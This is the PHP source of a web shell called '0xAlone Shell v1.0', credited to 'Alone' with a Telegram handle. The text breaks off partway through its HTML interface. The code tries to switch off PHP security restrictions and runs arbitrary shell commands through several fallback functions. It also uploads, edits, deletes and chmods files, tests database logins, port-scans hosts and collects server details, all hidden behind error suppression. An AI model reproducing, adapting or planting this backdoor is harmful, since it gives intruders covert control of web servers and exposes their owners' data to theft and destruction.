<?php
// 0xAlone Shell v1.0 
// Author: Alone
// Telegram: @hello_alone_bot

// Error suppression and configuration
@error_reporting(0);
@ini_set('display_errors', 0);
@ini_set('log_errors', 0);
@ini_set('max_execution_time', 0);
@set_time_limit(0);
@ini_set('memory_limit', '-1');

// Bypass security restrictions
if(function_exists('ini_set')) {
    @ini_set('open_basedir', NULL);
    @ini_set('safe_mode', 0);
    @ini_set('disable_functions', '');
    @ini_set('suhosin.executor.disable_eval', 0);
}

// Advanced bypass techniques
if(isset($_GET['bypass'])) {
    $bypass = $_GET['bypass'];
    if($bypass == 'open_basedir') {
        @ini_set('open_basedir', '/');
    } elseif($bypass == 'disable_functions') {
        @ini_set('disable_functions', '');
    } elseif($bypass == 'safe_mode') {
        @ini_set('safe_mode', 0);
    }
}

// Alternative function mapping for bypassing restrictions
 $func_alternatives = array(
    'exec' => array('system', 'exec', 'shell_exec', 'passthru', 'popen', 'proc_open', 'pcntl_exec'),
    'eval' => array('eval', 'assert', 'create_function', 'preg_replace', 'call_user_func'),
    'read' => array('file_get_contents', 'file', 'readfile', 'fopen', 'fread', 'fgets'),
    'write' => array('file_put_contents', 'fwrite', 'fputs')
);

// Dynamic function loader
function getWorkingFunction($type) {
    global $func_alternatives;
    $disabled = explode(',', @ini_get('disable_functions'));
    
    if(isset($func_alternatives[$type])) {
        foreach($func_alternatives[$type] as $func) {
            if(function_exists($func) && !in_array($func, $disabled)) {
                return $func;
            }
        }
    }
    return false;
}

// Enhanced path resolver with multiple fallback methods
function resolvePath() {
    $path = isset($_REQUEST['p']) ? $_REQUEST['p'] : (isset($_COOKIE['last_path']) ? $_COOKIE['last_path'] : '');
    
    if(empty($path)) {
        // Try multiple methods to get current directory
        $methods = array(
            function() { return @getcwd(); },
            function() { return @dirname($_SERVER['SCRIPT_FILENAME']); },
            function() { return @$_SERVER['DOCUMENT_ROOT']; },
            function() { return @dirname(__FILE__); },
            function() { return @realpath('.'); }
        );
        
        foreach($methods as $method) {
            $result = $method();
            if($result && @is_dir($result)) {
                $path = $result;
                break;
            }
        }
        
        if(empty($path)) $path = '.';
    }
    
    // Normalize path
    $path = str_replace(array('\\', '//'), '/', $path);
    $path = rtrim($path, '/') . '/';
    
    // Store in cookie for persistence
    @setcookie('last_path', $path, time() + 86400);
    
    // Validate path
    if(@is_dir($path)) return $path;
    if(@is_dir($real = @realpath($path))) return $real . '/';
    
    return './';
}

// Execute command with multiple fallback methods
function executeCommand($cmd) {
    $output = '';
    
    // Try different execution methods
    $methods = array(
        function($c) use(&$output) { 
            @ob_start();
            @system($c);
            $output = @ob_get_contents();
            @ob_end_clean();
            return $output;
        },
        function($c) use(&$output) { 
            @ob_start();
            @passthru($c);
            $output = @ob_get_contents();
            @ob_end_clean();
            return $output;
        },
        function($c) use(&$output) { 
            $output = @shell_exec($c);
            return $output;
        },
        function($c) use(&$output) { 
            $output = '';
            $handle = @popen($c, 'r');
            if($handle) {
                while(!@feof($handle)) {
                    $output .= @fread($handle, 512);
                }
                @pclose($handle);
            }
            return $output;
        },
        function($c) use(&$output) { 
            $proc = @proc_open($c, array(array('pipe', 'r'), array('pipe', 'w'), array('pipe', 'w')), $pipes);
            if(is_resource($proc)) {
                @fclose($pipes[0]);
                $output = @stream_get_contents($pipes[1]);
                @fclose($pipes[1]);
                @fclose($pipes[2]);
                @proc_close($proc);
            }
            return $output;
        }
    );
    
    foreach($methods as $method) {
        $result = $method($cmd);
        if($result !== null && $result !== false) {
            return $result;
        }
    }
    
    return "Command execution failed or disabled";
}

// Multi-method file reader
function readContent($file) {
    // Try different reading methods
    $methods = array(
        function($f) { return @file_get_contents($f); },
        function($f) { 
            $fp = @fopen($f, 'rb');
            if($fp) {
                $content = '';
                while(!@feof($fp)) $content .= @fread($fp, 8192);
                @fclose($fp);
                return $content;
            }
        },
        function($f) { 
            ob_start();
            @readfile($f);
            return ob_get_clean();
        },
        function($f) { return @implode('', @file($f)); }
    );
    
    foreach($methods as $method) {
        $result = $method($file);
        if($result !== false && $result !== null) return $result;
    }
    
    return '';
}

// Multi-method file writer
function writeContent($file, $data) {
    // Try different writing methods
    if(@file_put_contents($file, $data) !== false) return true;
    
    $fp = @fopen($file, 'wb');
    if($fp) {
        $result = @fwrite($fp, $data) !== false;
        @fclose($fp);
        return $result;
    }
    
    // Try temp file method
    $temp = @tempnam(@dirname($file), 'tmp');
    if(@file_put_contents($temp, $data) !== false) {
        return @rename($temp, $file);
    }
    
    return false;
}

// Enhanced directory scanner
function scanPath($dir) {
    $items = array();
    
    // Try different listing methods
    if(function_exists('scandir')) {
        $items = @scandir($dir);
    } elseif($handle = @opendir($dir)) {
        while(false !== ($item = @readdir($handle))) {
            $items[] = $item;
        }
        @closedir($handle);
    } elseif(function_exists('glob')) {
        $items = array_map('basename', @glob($dir . '*'));
    }
    
    return array_diff($items, array('.', '..', ''));
}

// File/folder deletion with recursion
function deleteItem($path) {
    if(@is_file($path)) {
        @chmod($path, 0777);
        return @unlink($path);
    } elseif(@is_dir($path)) {
        $items = scanPath($path);
        foreach($items as $item) {
            deleteItem($path . '/' . $item);
        }
        return @rmdir($path);
    }
    return false;
}

// Get file permissions
function getPermissions($file) {
    $perms = @fileperms($file);
    if($perms === false) return '---';
    
    $info = '';
    // Owner permissions
    $info .= (($perms & 0x0100) ? 'r' : '-');
    $info .= (($perms & 0x0080) ? 'w' : '-');
    $info .= (($perms & 0x0040) ? 'x' : '-');
    // Group permissions
    $info .= (($perms & 0x0020) ? 'r' : '-');
    $info .= (($perms & 0x0010) ? 'w' : '-');
    $info .= (($perms & 0x0008) ? 'x' : '-');
    // Other permissions
    $info .= (($perms & 0x0004) ? 'r' : '-');
    $info .= (($perms & 0x0002) ? 'w' : '-');
    $info .= (($perms & 0x0001) ? 'x' : '-');
    
    return $info;
}

// Check if file is writable (enhanced)
function isWritableEnhanced($file) {
    // Try multiple methods
    if(@is_writable($file)) return true;
    
    // Try to create temp file in directory
    if(@is_dir($file)) {
        $test = $file . '/.test_' . md5(time());
        if(@touch($test)) {
            @unlink($test);
            return true;
        }
    }
    
    // Check parent directory for files
    if(@is_file($file)) {
        $parent = @dirname($file);
        if(@is_writable($parent)) return true;
    }
    
    return false;
}

// Sort contents - folders first, then files
function sortContents($contents, $currentPath) {
    $folders = array();
    $files = array();
    
    foreach($contents as $item) {
        $itemPath = $currentPath . $item;
        if(@is_dir($itemPath)) {
            $folders[] = $item;
        } else {
            $files[] = $item;
        }
    }
    
    // Sort alphabetically
    sort($folders, SORT_NATURAL | SORT_FLAG_CASE);
    sort($files, SORT_NATURAL | SORT_FLAG_CASE);
    
    return array('folders' => $folders, 'files' => $files);
}

// Get system information
function getSystemInfo() {
    $info = array();
    
    // Basic info
    $info['os'] = @php_uname('s') . ' ' . @php_uname('r') . ' ' . @php_uname('v');
    $info['hostname'] = @php_uname('n');
    $info['user'] = @get_current_user();
    $info['php_version'] = @phpversion();
    $info['server'] = isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : 'Unknown';
    $info['ip'] = isset($_SERVER['SERVER_ADDR']) ? $_SERVER['SERVER_ADDR'] : 'Unknown';
    $info['port'] = isset($_SERVER['SERVER_PORT']) ? $_SERVER['SERVER_PORT'] : 'Unknown';
    
    // PHP info
    $info['disable_functions'] = @ini_get('disable_functions') ? @ini_get('disable_functions') : 'None';
    $info['open_basedir'] = @ini_get('open_basedir') ? @ini_get('open_basedir') : 'None';
    $info['safe_mode'] = @ini_get('safe_mode') ? 'On' : 'Off';
    $info['allow_url_fopen'] = @ini_get('allow_url_fopen') ? 'On' : 'Off';
    $info['allow_url_include'] = @ini_get('allow_url_include') ? 'On' : 'Off';
    $info['memory_limit'] = @ini_get('memory_limit');
    $info['max_execution_time'] = @ini_get('max_execution_time');
    $info['upload_max_filesize'] = @ini_get('upload_max_filesize');
    $info['post_max_size'] = @ini_get('post_max_size');
    
    // Disk space
    if(function_exists('disk_free_space')) {
        $free = @disk_free_space('/');
        $total = @disk_total_space('/');
        if($free !== false && $total !== false) {
            $info['disk_free'] = round($free / 1073741824, 2) . ' GB';
            $info['disk_total'] = round($total / 1073741824, 2) . ' GB';
            $info['disk_used'] = round(($total - $free) / 1073741824, 2) . ' GB';
            $info['disk_percent'] = round((($total - $free) / $total) * 100, 1) . '%';
        }
    }
    
    // MySQL info
    if(function_exists('mysql_connect') || function_exists('mysqli_connect')) {
        $info['mysql'] = 'Available';
    } else {
        $info['mysql'] = 'Not Available';
    }
    
    // Curl info
    if(function_exists('curl_version')) {
        $curl_version = @curl_version();
        $info['curl'] = $curl_version['version'];
    } else {
        $info['curl'] = 'Not Available';
    }
    
    return $info;
}

// Process current request
 $currentPath = resolvePath();
 $notification = '';
 $editMode = false;
 $editFile = '';
 $editContent = '';
 $commandOutput = '';
 $activeTab = 'filemanager';

// Handle POST operations
if($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Upload handler
    if(isset($_FILES['upload'])) {
        $destination = $currentPath . basename($_FILES['upload']['name']);
        if(@move_uploaded_file($_FILES['upload']['tmp_name'], $destination)) {
            $notification = array('type' => 'success', 'text' => 'Upload successful');
        } else {
            $content = readContent($_FILES['upload']['tmp_name']);
            if(writeContent($destination, $content)) {
                $notification = array('type' => 'success', 'text' => 'Upload successful');
            } else {
                $notification = array('type' => 'error', 'text' => 'Upload failed');
            }
        }
    }
    
    // Save edited file
    if(isset($_POST['save']) && isset($_POST['content'])) {
        $target = $currentPath . $_POST['save'];
        if(writeContent($target, $_POST['content'])) {
            $notification = array('type' => 'success', 'text' => 'Changes saved');
        } else {
            $notification = array('type' => 'error', 'text' => 'Save failed');
        }
    }
    
    // Create new file
    if(isset($_POST['newfile']) && isset($_POST['filecontent'])) {
        $newPath = $currentPath . $_POST['newfile'];
        if(writeContent($newPath, $_POST['filecontent'])) {
            $notification = array('type' => 'success', 'text' => 'File created');
        } else {
            $notification = array('type' => 'error', 'text' => 'Creation failed');
        }
    }
    
    // Create directory
    if(isset($_POST['newfolder'])) {
        $newDir = $currentPath . $_POST['newfolder'];
        if(@mkdir($newDir, 0777, true)) {
            $notification = array('type' => 'success', 'text' => 'Folder created');
        } else {
            $notification = array('type' => 'error', 'text' => 'Creation failed');
        }
    }
    
    // Rename item
    if(isset($_POST['oldname']) && isset($_POST['newname'])) {
        $oldPath = $currentPath . $_POST['oldname'];
        $newPath = $currentPath . $_POST['newname'];
        if(@rename($oldPath, $newPath)) {
            $notification = array('type' => 'success', 'text' => 'Renamed successfully');
        } else {
            $notification = array('type' => 'error', 'text' => 'Rename failed');
        }
    }
    
    // Change permissions
    if(isset($_POST['chmod_item']) && isset($_POST['chmod_value'])) {
        $target = $currentPath . $_POST['chmod_item'];
        $mode = octdec($_POST['chmod_value']);
        if(@chmod($target, $mode)) {
            $notification = array('type' => 'success', 'text' => 'Permissions changed');
        } else {
            $notification = array('type' => 'error', 'text' => 'Permission change failed');
        }
    }
    
    // Execute command
    if(isset($_POST['command'])) {
        $command = $_POST['command'];
        $commandOutput = executeCommand($command);
        $activeTab = 'terminal';
    }
    
    // Database connection
    if(isset($_POST['db_host']) && isset($_POST['db_user']) && isset($_POST['db_pass']) && isset($_POST['db_name'])) {
        $db_host = $_POST['db_host'];
        $db_user = $_POST['db_user'];
        $db_pass = $_POST['db_pass'];
        $db_name = $_POST['db_name'];
        
        if(function_exists('mysqli_connect')) {
            $conn = @mysqli_connect($db_host, $db_user, $db_pass, $db_name);
            if($conn) {
                $notification = array('type' => 'success', 'text' => 'Database connected successfully');
                @mysqli_close($conn);
            } else {
                $notification = array('type' => 'error', 'text' => 'Database connection failed: ' . @mysqli_connect_error());
            }
        } elseif(function_exists('mysql_connect')) {
            $conn = @mysql_connect($db_host, $db_user, $db_pass);
            if($conn && @mysql_select_db($db_name, $conn)) {
                $notification = array('type' => 'success', 'text' => 'Database connected successfully');
                @mysql_close($conn);
            } else {
                $notification = array('type' => 'error', 'text' => 'Database connection failed');
            }
        } else {
            $notification = array('type' => 'error', 'text' => 'MySQL functions not available');
        }
        $activeTab = 'database';
    }
    
    // Network scan
    if(isset($_POST['scan_host']) && isset($_POST['scan_port_start']) && isset($_POST['scan_port_end'])) {
        $host = $_POST['scan_host'];
        $port_start = intval($_POST['scan_port_start']);
        $port_end = intval($_POST['scan_port_end']);
        
        $open_ports = array();
        for($port = $port_start; $port <= $port_end; $port++) {
            $fp = @fsockopen($host, $port, $errno, $errstr, 1);
            if($fp) {
                $open_ports[] = $port;
                @fclose($fp);
            }
        }
        
        if(!empty($open_ports)) {
            $notification = array('type' => 'success', 'text' => 'Open ports: ' . implode(', ', $open_ports));
        } else {
            $notification = array('type' => 'error', 'text' => 'No open ports found');
        }
        $activeTab = 'network';
    }
}

// Handle GET operations
if(isset($_GET['do'])) {
    $action = $_GET['do'];
    
    // Delete operation
    if($action === 'delete' && isset($_GET['item'])) {
        $target = $currentPath . $_GET['item'];
        if(deleteItem($target)) {
            $notification = array('type' => 'success', 'text' => 'Deleted successfully');
        } else {
            $notification = array('type' => 'error', 'text' => 'Delete failed');
        }
    }
    
    // Edit operation
    if($action === 'edit' && isset($_GET['item'])) {
        $editMode = true;
        $editFile = $_GET['item'];
        $editContent = readContent($currentPath . $editFile);
        $activeTab = 'filemanager';
    }
    
    // Download operation
    if($action === 'download' && isset($_GET['item'])) {
        $downloadPath = $currentPath . $_GET['item'];
        if(@is_file($downloadPath)) {
            @ob_clean();
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="' . basename($downloadPath) . '"');
            header('Content-Length: ' . @filesize($downloadPath));
            @readfile($downloadPath);
            exit;
        }
    }
}

// Handle tab switching
if(isset($_GET['tab'])) {
    $activeTab = $_GET['tab'];
}

// Get directory contents and sort them
 $rawContents = scanPath($currentPath);
 $sortedContents = sortContents($rawContents, $currentPath);

// System information
 $systemInfo = getSystemInfo();

?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/7.3.1/css/all.min.css" integrity="sha512-QeR2VH+lsBE5LSAe1Q5EnTBbe7XTBubt8dG93Y7gidSgdMCr8nVqKcfKAMyN96SV8KDbZVTDXChatu5G2KQGzg==" crossorigin="anonymous" referrerpolicy="no-referrer">
    <title>Alone Shell v1.0 </title>
<audio autoplay> <source src="https://www.soundjay.com/buttons/beep-24.mp3" type="audio/mpeg"></audio>
    <style>
    :root {
        /* Cyber/Hacker Tactical Color Palette */
        --bg-main: #04070a;
        --bg-panel: #0a0f16;
        --bg-surface: #0e1622;
        --bg-elevated: #141f2f;
        
        --accent-green: #00ff66;
        --accent-green-dim: rgba(0, 255, 102, 0.15);
        --accent-cyan: #00e5ff;
        --accent-cyan-dim: rgba(0, 229, 255, 0.12);
        --accent-red: #ff3366;
        --accent-red-dim: rgba(255, 51, 102, 0.15);
        --accent-amber: #ffb800;
        --accent-amber-dim: rgba(255, 184, 0, 0.15);
        
        --border-color: #1a2838;
        --border-bright: #2d425c;
        
        --text-primary: #e2eaf4;
        --text-secondary: #748ba6;
        --text-dim: #43546a;
        
        --font-mono: 'JetBrains Mono', 'Consolas', monospace;
        --font-display: 'Rajdhani', sans-serif;
        
        --glow-green: 0 0 12px rgba(0, 255, 102, 0.35);
        --glow-cyan: 0 0 12px rgba(0, 229, 255, 0.35);
    }

    * { margin: 0; padding: 0; box-sizing: border-box; }

    /* Tactical Scanline Background Effect */
    body {
        font-family: var(--font-mono);
        background: var(--bg-main);
        background-image: 
            radial-gradient(circle at 50% 0%, rgba(0, 229, 255, 0.05), transparent 60%),
            linear-gradient(rgba(14, 22, 34, 0.2) 1px, transparent 1px),
            linear-gradient(90deg, rgba(14, 22, 34, 0.2) 1px, transparent 1px);
        background-size: 100% 100%, 20px 20px, 20px 20px;
        color: var(--text-primary);
        min-height: 100vh;
        padding: 24px;
        letter-spacing: -0.2px;
    }

    /* Outer Frame */
    .container {
        max-width: 1440px;
        margin: 0 auto;
        background: var(--bg-panel);
        border-radius: 4px;
        border: 1px solid var(--border-color);
        box-shadow: 0 0 35px rgba(0, 0, 0, 0.8), 0 0 1px 1px rgba(0, 229, 255, 0.15);
        overflow: hidden;
        position: relative;
    }

    /* Corner Accent Decals */
    .container::before {
        content: '';
        position: absolute;
        top: 0;
        left: 0;
        width: 8px;
        height: 8px;
        border-top: 2px solid var(--accent-green);
        border-left: 2px solid var(--accent-green);
        z-index: 10;
    }

    /* Header */
    .header {
        background: linear-gradient(180deg, #111a26 0%, #0c131c 100%);
        color: var(--text-primary);
        padding: 20px 25px;
        border-bottom: 1px solid var(--border-color);
        position: relative;
    }

    .header::after {
        content: '';
        position: absolute;
        bottom: -1px;
        left: 0;
        height: 1px;
        width: 180px;
        background: var(--accent-green);
        box-shadow: var(--glow-green);
    }

    .header h1 {
        font-family: var(--font-display);
        font-size: 26px;
        font-weight: 700;
        letter-spacing: 1.5px;
        text-transform: uppercase;
        margin-bottom: 12px;
        display: flex;
        align-items: center;
        gap: 12px;
        color: #ffffff;
    }

    .header h1 .eagle {
        font-size: 24px;
        color: var(--accent-green);
        filter: drop-shadow(0 0 8px rgba(0, 255, 102, 0.6));
    }

    .sys-info {
        display: flex;
        gap: 10px;
        font-size: 11px;
        flex-wrap: wrap;
    }

    .sys-info span {
        display: flex;
        align-items: center;
        gap: 6px;
        background: rgba(0, 0, 0, 0.4);
        padding: 4px 10px;
        border-radius: 2px;
        border: 1px solid var(--border-color);
        color: var(--text-secondary);
    }

    .sys-info span strong {
        color: var(--accent-cyan);
        font-weight: 500;
    }

    /* Tactical Navigation Tabs */
    .tabs {
        display: flex;
        background: #080d14;
        border-bottom: 1px solid var(--border-color);
        overflow-x: auto;
    }

    .tab {
        padding: 12px 24px;
        cursor: pointer;
        color: var(--text-secondary);
        font-family: var(--font-display);
        font-size: 14px;
        font-weight: 600;
        letter-spacing: 1px;
        text-transform: uppercase;
        transition: all 0.2s ease;
        position: relative;
        border-right: 1px solid rgba(255, 255, 255, 0.03);
    }

    .tab:hover {
        color: var(--text-primary);
        background: var(--bg-surface);
    }

    .tab.active {
        color: var(--accent-green);
        background: var(--bg-panel);
    }

    .tab.active::after {
        content: '';
        position: absolute;
        bottom: 0;
        left: 0;
        width: 100%;
        height: 2px;
        background: var(--accent-green);
        box-shadow: var(--glow-green);
    }

    .tab-icon {
        margin-right: 6px;
        color: var(--accent-green);
    }

    .tab-content {
        display: none;
        padding: 24px;
        background: var(--bg-panel);
    }

    .tab-content.active {
        display: block;
    }

    /* Alerts / Notifications */
    .notification {
        padding: 12px 18px;
        margin-bottom: 20px;
        border-radius: 2px;
        font-size: 13px;
        display: flex;
        align-items: center;
        border-left: 3px solid;
    }

    .notification.success {
        background: var(--accent-green-dim);
        color: var(--accent-green);
        border-color: var(--accent-green);
    }

    .notification.error {
        background: var(--accent-red-dim);
        color: var(--accent-red);
        border-color: var(--accent-red);
    }

    /* Command / Path Bar */
    .path-bar {
        display: flex;
        gap: 10px;
        margin-bottom: 20px;
        background: var(--bg-surface);
        padding: 6px;
        border: 1px solid var(--border-color);
        border-radius: 3px;
    }

    .path-bar input {
        flex: 1;
        padding: 8px 14px;
        background: var(--bg-main);
        border: 1px solid var(--border-color);
        color: var(--accent-green);
        font-family: var(--font-mono);
        font-size: 13px;
        outline: none;
    }

    .path-bar input:focus {
        border-color: var(--accent-cyan);
        box-shadow: var(--glow-cyan);
    }

    /* Buttons */
    .btn {
        padding: 8px 18px;
        background: var(--bg-elevated);
        color: var(--text-primary);
        border: 1px solid var(--border-bright);
        border-radius: 2px;
        cursor: pointer;
        font-family: var(--font-display);
        font-size: 14px;
        font-weight: 600;
        letter-spacing: 0.8px;
        text-transform: uppercase;
        transition: all 0.2s;
    }

    .btn:hover {
        background: var(--border-bright);
        box-shadow: 0 0 10px rgba(0, 0, 0, 0.5);
    }

    .btn-success {
        background: var(--accent-green-dim);
        color: var(--accent-green);
        border-color: rgba(0, 255, 102, 0.4);
    }

    .btn-success:hover {
        background: var(--accent-green);
        color: #000;
        box-shadow: var(--glow-green);
    }

    .btn-danger {
        background: var(--accent-red-dim);
        color: var(--accent-red);
        border-color: rgba(255, 51, 102, 0.4);
    }

    .btn-danger:hover {
        background: var(--accent-red);
        color: #fff;
        box-shadow: 0 0 12px rgba(255, 51, 102, 0.4);
    }

    .btn-warning {
        background: var(--accent-amber-dim);
        color: var(--accent-amber);
        border-color: rgba(255, 184, 0, 0.4);
    }

    .btn-warning:hover {
        background: var(--accent-amber);
        color: #000;
        box-shadow: 0 0 12px rgba(255, 184, 0, 0.4);
    }

    .btn-small {
        padding: 4px 10px;
        font-size: 11px;
    }

    /* Command Strip / Tools */
    .tools {
        display: flex;
        gap: 12px;
        flex-wrap: wrap;
        margin-bottom: 20px;
    }

    .tool-group {
        display: flex;
        align-items: center;
        gap: 10px;
        padding: 8px 14px;
        background: var(--bg-surface);
        border: 1px solid var(--border-color);
        border-radius: 2px;
    }

    .tool-group label {
        font-size: 11px;
        color: var(--accent-cyan);
        text-transform: uppercase;
        letter-spacing: 0.5px;
    }

    .tool-group input[type="file"],
    .tool-group input[type="text"],
    .tool-group input[type="password"],
    .tool-group input[type="number"] {
        padding: 5px 10px;
        background: var(--bg-main);
        border: 1px solid var(--border-color);
        color: var(--text-primary);
        font-family: var(--font-mono);
        font-size: 12px;
        border-radius: 2px;
    }

    .tool-group input:focus {
        outline: none;
        border-color: var(--accent-green);
    }

    /* Tactical File Table */
    .file-table {
        width: 100%;
        background: var(--bg-surface);
        border-radius: 2px;
        overflow: hidden;
        border: 1px solid var(--border-color);
        border-collapse: collapse;
    }

    .file-table thead {
        background: #080d14;
    }

    .file-table th {
        padding: 12px 16px;
        text-align: left;
        font-family: var(--font-display);
        font-size: 13px;
        font-weight: 600;
        color: var(--text-secondary);
        text-transform: uppercase;
        letter-spacing: 1px;
        border-bottom: 1px solid var(--border-bright);
    }

    .file-table td {
        padding: 9px 16px;
        border-top: 1px solid #131c28;
        font-size: 13px;
        color: var(--text-primary);
    }

    .file-table tbody tr {
        transition: background 0.15s ease;
    }

    .file-table tbody tr:hover {
        background: rgba(0, 229, 255, 0.04);
    }

    .file-table tbody tr.folder-row {
        background: rgba(0, 255, 102, 0.02);
    }

    .file-table a {
        color: var(--accent-cyan);
        text-decoration: none;
        font-weight: 400;
        display: inline-flex;
        align-items: center;
        gap: 8px;
    }

    .file-table a:hover {
        color: #ffffff;
        text-shadow: var(--glow-cyan);
    }

    .file-icon {
        color: var(--accent-green);
    }

    .file-actions {
        display: flex;
        gap: 6px;
    }

    .file-actions a {
        padding: 3px 8px;
        background: var(--bg-elevated);
        color: var(--text-secondary);
        border: 1px solid var(--border-color);
        border-radius: 2px;
        font-size: 11px;
        text-transform: uppercase;
    }

    .file-actions a:hover {
        background: var(--accent-cyan-dim);
        color: var(--accent-cyan);
        border-color: var(--accent-cyan);
    }

    .file-actions a.delete:hover {
        background: var(--accent-red-dim);
        color: var(--accent-red);
        border-color: var(--accent-red);
        text-shadow: none;
    }

    /* System Permissions */
    .perm-writable {
        color: var(--accent-green) !important;
        font-weight: 500;
    }

    .perm-readonly {
        color: var(--accent-red) !important;
        font-weight: 500;
    }

    .perm-indicator {
        display: inline-block;
        width: 6px;
        height: 6px;
        border-radius: 50%;
        margin-right: 6px;
    }

    .perm-indicator.writable {
        background: var(--accent-green);
        box-shadow: 0 0 8px var(--accent-green);
    }

    .perm-indicator.readonly {
        background: var(--accent-red);
        box-shadow: 0 0 8px var(--accent-red);
    }

    /* Code Editor */
    .edit-area {
        width: 100%;
        min-height: 420px;
        padding: 16px;
        background: var(--bg-main);
        border: 1px solid var(--border-color);
        color: var(--accent-green);
        font-family: var(--font-mono);
        font-size: 13px;
        line-height: 1.6;
        border-radius: 2px;
        outline: none;
    }

    .edit-area:focus {
        border-color: var(--accent-green);
        box-shadow: var(--glow-green);
    }

    /* Terminal Console */
    .terminal {
        background: #020407;
        border-radius: 3px;
        padding: 16px;
        border: 1px solid var(--border-color);
        box-shadow: inset 0 0 15px rgba(0, 0, 0, 0.9);
    }

    .terminal-output {
        background: transparent;
        padding: 10px;
        color: var(--accent-green);
        font-family: var(--font-mono);
        font-size: 13px;
        line-height: 1.5;
        min-height: 220px;
        max-height: 450px;
        overflow-y: auto;
        white-space: pre-wrap;
        margin-bottom: 12px;
        text-shadow: 0 0 3px rgba(0, 255, 102, 0.3);
    }

    .terminal-input {
        display: flex;
        gap: 10px;
        background: var(--bg-panel);
        border: 1px solid var(--border-bright);
        padding: 4px 8px;
        border-radius: 2px;
    }

    .terminal-input::before {
        content: "root@sec:~#";
        display: flex;
        align-items: center;
        color: var(--accent-cyan);
        font-size: 13px;
        font-weight: bold;
    }

    .terminal-input input {
        flex: 1;
        padding: 8px;
        background: transparent;
        border: none;
        color: #ffffff;
        font-family: var(--font-mono);
        font-size: 13px;
        outline: none;
    }

    /* Hardware / Telemetry Info Grid */
    .info-grid {
        display: grid;
        grid-template-columns: repeat(auto-fill, minmax(320px, 1fr));
        gap: 16px;
    }

    .info-card {
        background: var(--bg-surface);
        border-radius: 2px;
        padding: 18px;
        border: 1px solid var(--border-color);
        position: relative;
    }

    .info-card::before {
        content: '';
        position: absolute;
        top: 0;
        left: 0;
        width: 100%;
        height: 2px;
        background: var(--border-bright);
    }

    .info-card h3 {
        color: var(--accent-cyan);
        font-family: var(--font-display);
        font-size: 16px;
        letter-spacing: 1px;
        text-transform: uppercase;
        margin-bottom: 14px;
        display: flex;
        align-items: center;
        gap: 8px;
    }

    .info-item {
        display: flex;
        justify-content: space-between;
        padding: 8px 0;
        border-bottom: 1px solid #131c28;
    }

    .info-item:last-child {
        border-bottom: none;
    }

    .info-label {
        color: var(--text-secondary);
        font-size: 12px;
    }

    .info-value {
        color: var(--text-primary);
        font-size: 12px;
        font-weight: 500;
    }

    .progress-bar {
        width: 100%;
        height: 4px;
        background: var(--bg-main);
        border-radius: 0;
        overflow: hidden;
        margin-top: 6px;
    }

    .progress-fill {
        height: 100%;
        background: var(--accent-green);
        box-shadow: var(--glow-green);
    }

    /* Modal / Popups */
    .modal {
        display: none;
        position: fixed;
        inset: 0;
        background: rgba(3, 6, 10, 0.88);
        backdrop-filter: blur(4px);
        z-index: 1000;
    }

    .modal.active {
        display: flex;
        align-items: center;
        justify-content: center;
    }

    .modal-content {
        background: var(--bg-surface);
        padding: 24px;
        border-radius: 2px;
        width: 90%;
        max-width: 500px;
        border: 1px solid var(--border-bright);
        box-shadow: 0 0 40px rgba(0, 0, 0, 0.9), 0 0 1px 1px var(--accent-green);
    }

    .modal-header {
        margin-bottom: 16px;
        font-family: var(--font-display);
        font-size: 18px;
        font-weight: 600;
        text-transform: uppercase;
        letter-spacing: 1px;
        color: var(--accent-green);
    }

    .modal-body input,
    .modal-body textarea {
        width: 100%;
        padding: 10px;
        margin-bottom: 12px;
        background: var(--bg-main);
        border: 1px solid var(--border-color);
        color: var(--text-primary);
        font-family: var(--font-mono);
        border-radius: 2px;
        font-size: 13px;
        outline: none;
    }

    .modal-body input:focus,
    .modal-body textarea:focus {
        border-color: var(--accent-cyan);
    }

    /* Floating Telegram / Link Action */
    .telegram-btn {
        position: fixed;
        bottom: 20px;
        right: 20px;
        background: var(--bg-surface);
        color: var(--accent-cyan);
        padding: 10px 18px;
        border-radius: 2px;
        display: flex;
        align-items: center;
        gap: 8px;
        font-family: var(--font-display);
        font-size: 14px;
        font-weight: 600;
        letter-spacing: 1px;
        text-transform: uppercase;
        border: 1px solid var(--accent-cyan);
        box-shadow: 0 0 15px rgba(0, 229, 255, 0.2);
        transition: all 0.2s;
        text-decoration: none;
    }

    .telegram-btn:hover {
        background: var(--accent-cyan);
        color: #000;
        box-shadow: var(--glow-cyan);
        transform: translateY(-2px);
    }

    /* Separators & Miscellaneous */
    .separator-row td {
        background: #080d14 !important;
        color: var(--accent-cyan) !important;
        font-family: var(--font-display);
        font-size: 11px;
        letter-spacing: 1.5px;
        padding: 6px 16px !important;
        border-top: 1px solid var(--border-color) !important;
        border-bottom: 1px solid var(--border-color) !important;
    }

    .empty {
        text-align: center;
        padding: 40px;
        color: var(--text-dim);
        font-style: italic;
    }

    /* Responsive */
    @media (max-width: 768px) {
        body { padding: 10px; }
        .tools { flex-direction: column; }
        .file-actions { flex-direction: column; }
        .info-grid { grid-template-columns: 1fr; }
    }
</style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1><span class="eagle">Alone</span> Shell v1.0</h1>
            <div class="sys-info">
                <span><strong>OS:</strong> <?php echo htmlspecialchars($systemInfo['os']); ?></span>
                <span><strong>PHP:</strong> <?php echo htmlspecialchars($systemInfo['php_version']); ?></span>
                <span><strong>Server:</strong> <?php echo htmlspecialchars($systemInfo['server']); ?></span>
                <span><strong>User:</strong> <?php echo htmlspecialchars($systemInfo['user']); ?></span>
                <span><strong>IP:</strong> <?php echo htmlspecialchars($systemInfo['ip']); ?></span>
            </div>
        </div>
        
        <?php if($notification): ?>
        <div class="notification <?php echo $notification['type']; ?>">
            <?php echo htmlspecialchars($notification['text']); ?>
        </div>
        <?php endif; ?>
        
        <div class="tabs">
            <div class="tab <?php echo $activeTab === 'filemanager' ? 'active' : ''; ?>" onclick="switchTab('filemanager')">
                <span class="tab-icon"><i class="fa-solid fa-folder"></i></span> File Manager
            </div>
            <div class="tab <?php echo $activeTab === 'terminal' ? 'active' : ''; ?>" onclick="switchTab('terminal')">
                <span class="tab-icon"><i class="fa-solid fa-terminal"></i></span> Terminal
            </div>
            <div class="tab <?php echo $activeTab === 'info' ? 'active' : ''; ?>" onclick="switchTab('info')">
